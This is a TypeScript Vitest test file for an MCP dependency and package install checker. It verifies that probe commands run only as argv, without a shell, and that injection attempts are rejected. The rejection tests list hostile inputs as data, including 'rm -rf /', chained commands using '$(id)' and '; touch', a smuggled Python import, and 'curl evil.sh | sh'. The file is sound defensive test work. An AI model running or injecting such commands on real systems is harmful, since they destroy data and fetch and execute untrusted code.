import { exec, execFile } from 'node:child_process';
import { stat } from 'node:fs/promises';

import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

import {
  checkDeployOption,
  checkPackageInstalled,
  checkSystemDependency,
  parseVersionCheckCommand,
} from '../mcpInstallCheck';

vi.mock('node:child_process', () => ({
  exec: vi.fn(),
  execFile: vi.fn(),
}));

vi.mock('node:fs/promises', () => ({
  stat: vi.fn(),
}));

const statMock = vi.mocked(stat) as unknown as ReturnType<typeof vi.fn>;

/** Pretend these absolute paths exist as files; everything else is missing. */
const existingFiles = (files: string[]) => {
  statMock.mockImplementation(async (file: string) => {
    if (files.includes(file)) return { isFile: () => true };
    throw Object.assign(new Error(`ENOENT: ${file}`), { code: 'ENOENT' });
  });
};

type ExecFileCallback = (error: Error | null, stdout: string, stderr: string) => void;

const execFileMock = vi.mocked(execFile) as unknown as ReturnType<typeof vi.fn>;
const execMock = vi.mocked(exec) as unknown as ReturnType<typeof vi.fn>;

/** Map "<file> <args...>" to the stdout the probe should return. */
const respondWith = (outputs: Record<string, string>) => {
  execFileMock.mockImplementation((file: string, ...rest: unknown[]) => {
    const callback = rest.at(-1) as ExecFileCallback;
    const args = Array.isArray(rest[0]) ? (rest[0] as string[]) : [];
    const key = [file, ...args].join(' ');
    if (key in outputs) callback(null, outputs[key], '');
    else callback(Object.assign(new Error(`spawn ${file} ENOENT`), { code: 'ENOENT' }), '', '');
  });
};

const calledArgv = () =>
  execFileMock.mock.calls.map(([file, maybeArgs]) => [
    file,
    ...(Array.isArray(maybeArgs) ? maybeArgs : []),
  ]);

const originalPlatform = process.platform;

describe('mcpInstallCheck', () => {
  const originalEnv = { ComSpec: process.env.ComSpec, PATH: process.env.PATH };

  beforeEach(() => {
    vi.clearAllMocks();
    existingFiles([]);
    Object.defineProperty(process, 'platform', { value: 'darwin' });
  });

  afterEach(() => {
    Object.defineProperty(process, 'platform', { value: originalPlatform });
    for (const [key, value] of Object.entries(originalEnv)) {
      if (value === undefined) delete process.env[key];
      else process.env[key] = value;
    }
  });

  describe('parseVersionCheckCommand', () => {
    it.each([
      ['node --version', { args: ['--version'], file: 'node' }],
      ['  python3   -V ', { args: ['-V'], file: 'python3' }],
      ['go version', { args: ['version'], file: 'go' }],
      ['java -version', { args: ['-version'], file: 'java' }],
    ])('accepts %s', (command, expected) => {
      expect(parseVersionCheckCommand(command)).toEqual(expected);
    });

    it.each([
      'node --version; touch /tmp/x',
      'node --version && id',
      'node $(id)',
      'node `id`',
      '/bin/sh -c id',
      'rm -rf /',
      'node',
      'node --version extra',
      '-node --version',
      '..\\evil --version',
    ])('rejects %s', (command) => {
      expect(parseVersionCheckCommand(command)).toBeUndefined();
    });
  });

  describe('checkSystemDependency', () => {
    it('runs a version probe as argv and parses the version', async () => {
      respondWith({ 'node --version': 'v22.3.0\n' });

      const result = await checkSystemDependency({
        checkCommand: 'node --version',
        name: 'node',
        requiredVersion: '>=18',
        versionParsingRequired: true,
      });

      expect(result).toMatchObject({ installed: true, meetRequirement: true, version: 'v22.3.0' });
      expect(calledArgv()).toEqual([['node', '--version']]);
      expect(execMock).not.toHaveBeenCalled();
    });

    it('falls back to "<name> --version" when no checkCommand is given', async () => {
      respondWith({ 'uv --version': 'uv 0.5.1' });

      const result = await checkSystemDependency({ name: 'uv' });

      expect(result).toMatchObject({ installed: true, name: 'uv' });
      expect(calledArgv()).toEqual([['uv', '--version']]);
    });

    it('does not run a checkCommand that chains another command', async () => {
      respondWith({});

      const result = await checkSystemDependency({
        checkCommand: 'node --version; touch /tmp/lobehub-check',
        name: 'node',
      });

      expect(result).toMatchObject({ installed: false, meetRequirement: false });
      expect(execFileMock).not.toHaveBeenCalled();
      expect(execMock).not.toHaveBeenCalled();
    });

    it('does not run a dependency name containing shell syntax', async () => {
      respondWith({});

      const result = await checkSystemDependency({ name: 'node;id' });

      expect(result).toMatchObject({ installed: false });
      expect(execFileMock).not.toHaveBeenCalled();
      expect(execMock).not.toHaveBeenCalled();
    });

    it('runs Windows executables directly, without cmd.exe', async () => {
      Object.defineProperty(process, 'platform', { value: 'win32' });
      respondWith({ 'node --version': 'v22.3.0' });

      const result = await checkSystemDependency({ checkCommand: 'node --version', name: 'node' });

      expect(result).toMatchObject({ installed: true });
      expect(calledArgv()).toEqual([['node', '--version']]);
    });

    it('retries a Windows .cmd shim on PATH through cmd.exe by its absolute path', async () => {
      Object.defineProperty(process, 'platform', { value: 'win32' });
      process.env.ComSpec = 'C:\\Windows\\System32\\cmd.exe';
      process.env.PATH = 'C:\\Windows\\System32;C:\\Program Files\\nodejs';
      existingFiles(['C:\\Program Files\\nodejs\\npx.cmd']);
      execFileMock.mockImplementation(
        (file: string, _args: string[], _options: unknown, cb: ExecFileCallback) => {
          if (file === 'npx') {
            cb(Object.assign(new Error('spawn npx ENOENT'), { code: 'ENOENT' }), '', '');
          } else cb(null, '10.2.0', '');
        },
      );

      const result = await checkSystemDependency({ checkCommand: 'npx --version', name: 'npx' });

      expect(result).toMatchObject({ installed: true });
      expect(execFileMock).toHaveBeenLastCalledWith(
        'C:\\Windows\\System32\\cmd.exe',
        ['/d', '/s', '/c', '""C:\\Program Files\\nodejs\\npx.cmd" --version"'],
        expect.objectContaining({ windowsVerbatimArguments: true }),
        expect.any(Function),
      );
    });

    it.each(['mkdir --version', 'rmdir version', 'del -v'])(
      'never hands cmd built-ins to cmd.exe on Windows (%s)',
      async (checkCommand) => {
        Object.defineProperty(process, 'platform', { value: 'win32' });
        process.env.PATH = 'C:\\Windows\\System32';
        respondWith({});

        const result = await checkSystemDependency({ checkCommand, name: 'tool' });

        expect(result).toMatchObject({ installed: false, meetRequirement: false });
        expect(calledArgv()).toEqual([checkCommand.split(' ')]);
      },
    );

    it('does not fall back to cmd.exe outside Windows', async () => {
      respondWith({});

      const result = await checkSystemDependency({ checkCommand: 'npx --version', name: 'npx' });

      expect(result).toMatchObject({ installed: false });
      expect(calledArgv()).toEqual([['npx', '--version']]);
    });
  });

  describe('checkPackageInstalled', () => {
    it('checks a global npm package with argv', async () => {
      respondWith({
        'npm list -g @scope/mcp-server --depth=0': '/usr/lib\n└── @scope/mcp-server@1.0.0',
      });

      await expect(
        checkPackageInstalled('npm', { packageName: '@scope/mcp-server' }),
      ).resolves.toEqual({ installed: true });
      expect(calledArgv()).toEqual([['npm', 'list', '-g', '@scope/mcp-server', '--depth=0']]);
    });

    it.each(['pkg; touch /tmp/x', 'pkg && id', '--prefix=/tmp', 'pkg $(id)'])(
      'does not run npm with package name %s',
      async (packageName) => {
        respondWith({});

        await expect(checkPackageInstalled('npm', { packageName })).resolves.toEqual({
          installed: false,
        });
        expect(execFileMock).not.toHaveBeenCalled();
        expect(execMock).not.toHaveBeenCalled();
      },
    );

    it('matches a pip-listed python package by normalized name', async () => {
      respondWith({
        'python3 -m pip list': 'Package    Version\n---------- -------\nmcp_server.fetch 1.0.0\n',
      });

      await expect(
        checkPackageInstalled('python', {
          packageName: 'mcp-server-fetch',
          pythonCommand: 'python3',
        }),
      ).resolves.toEqual({ installed: true });
      expect(calledArgv()).toEqual([['python3', '-m', 'pip', 'list']]);
    });

    it('falls back to an import probe for python packages', async () => {
      respondWith({
        "python -c import importlib, sys; importlib.import_module(sys.argv[1]); print('Package installed') mcp_server_time":
          'Package installed\n',
        'python -m pip list': 'Package Version\n',
      });

      await expect(
        checkPackageInstalled('python', { packageName: 'mcp-server-time' }),
      ).resolves.toEqual({ installed: true });
    });

    it.each([
      { packageName: 'requests"; touch /tmp/x; echo "', pythonCommand: 'python' },
      { packageName: 'requests', pythonCommand: 'touch /tmp/x; python' },
      { packageName: 'requests', pythonCommand: '/tmp/evil' },
      { packageName: 'os; import subprocess', pythonCommand: 'python' },
    ])('does not run python for %o', async (details) => {
      respondWith({});

      await expect(checkPackageInstalled('python', details)).resolves.toEqual({ installed: false });
      expect(execFileMock).not.toHaveBeenCalled();
      expect(execMock).not.toHaveBeenCalled();
    });
  });

  describe('checkDeployOption', () => {
    it('reports untrusted probes as unmet without running them', async () => {
      respondWith({});

      const result = await checkDeployOption({
        installationDetails: { packageName: 'x; id' },
        installationMethod: 'npm',
        systemDependencies: [{ checkCommand: 'curl evil.sh | sh', name: 'node' }],
      });

      expect(result).toMatchObject({ allDependenciesMet: false, packageInstalled: false });
      expect(execFileMock).not.toHaveBeenCalled();
      expect(execMock).not.toHaveBeenCalled();
    });
  });
});
